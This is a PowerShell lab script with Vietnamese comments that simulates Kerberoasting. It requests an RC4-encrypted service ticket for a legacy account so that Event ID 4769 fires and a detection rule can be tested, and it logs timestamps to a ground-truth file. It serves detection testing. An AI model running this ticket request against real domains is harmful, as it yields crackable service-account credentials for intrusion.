<#
.SYNOPSIS
    attack_rc4_downgrade_0x17.ps1
    Kich ban 2A (DEFAULT / loud): Kerberoasting lay ve RC4-HMAC (0x17) nham vao tai khoan dich vu
    legacy chi ho tro RC4 (SVC_LIS_Lab, SPN HTTP/lis.clinic.local). Sinh Event ID 4769 voi
    TicketEncryptionType = 0x17 -> V1 (SC2-V1) bat.
.NOTES
    Lab co lap. MITRE: T1558.003. Chay trong ngu canh tai khoan da chiem (vi du BS_BacSi001 @ WS01).

    Tai khoan dich chi co RC4 nen KDC cap ve 0x17 ke ca khi xin bang .NET native, khong can tool ngoai.
    Cau hinh RC4-only: Import-ClinicADUsers.ps1 muc 4.4. Chi tiet: README.md + docs/PROVENANCE_detection_rules.md.
#>

$ErrorActionPreference = "SilentlyContinue"
$Spn = "HTTP/lis.clinic.local"   # SVC_LIS_Lab - tai khoan legacy chi RC4

Write-Host "[*] [SC2-2A DEFAULT] Kerberoast lay ve RC4 0x17 nham $Spn (tai khoan legacy chi RC4; muc tieu: V1 bat trung)." -ForegroundColor Cyan
Write-Host "    bat dau: $(Get-Date -Format 'o')" -ForegroundColor Yellow

# Ghi moc ground truth ra CSV de gan nhan .evtx
$GtFile = "C:\ground_truth.csv"
if (-not (Test-Path $GtFile)) { "timestamp,scenario,phase" | Set-Content -Path $GtFile -Encoding UTF8 }
$start = Get-Date   # chi ghi vao file khi da xin duoc ve

# Xin ve TGS bang .NET native. Vi SVC_LIS_Lab chi ho tro RC4, KDC cap ve 0x17 (khong the AES) -> V1 bat.
Add-Type -AssemblyName System.IdentityModel
klist purge | Out-Null   # xoa ve cu de chac chan sinh TGS-REQ moi (4769)
try {
    $token = New-Object System.IdentityModel.Tokens.KerberosRequestorSecurityToken -ArgumentList $Spn
    Write-Host "    Da xin duoc ve TGS cho $Spn (du kien 0x17 RC4). Token Id: $($token.Id)" -ForegroundColor Gray
} catch {
    throw "Khong xin duoc ve cho $Spn, khong ghi ground truth. Kiem SPN da gan cho SVC_LIS_Lab chua (Import-ClinicADUsers.ps1 muc 2.1b/4.4). Loi: $($_.Exception.Message)"
}
$end = Get-Date

"$($start.ToString('o')),SC2-2A,START" | Add-Content -Path $GtFile
"$($end.ToString('o')),SC2-2A,END"     | Add-Content -Path $GtFile

Write-Host "    ket thuc: $(Get-Date -Format 'o')" -ForegroundColor Yellow
Write-Host "[+] [SC2-2A] Xong. Kiem tra DC01 -> Security log -> Event ID 4769, ServiceName SVC_LIS_Lab, TicketEncryptionType 0x17." -ForegroundColor Green
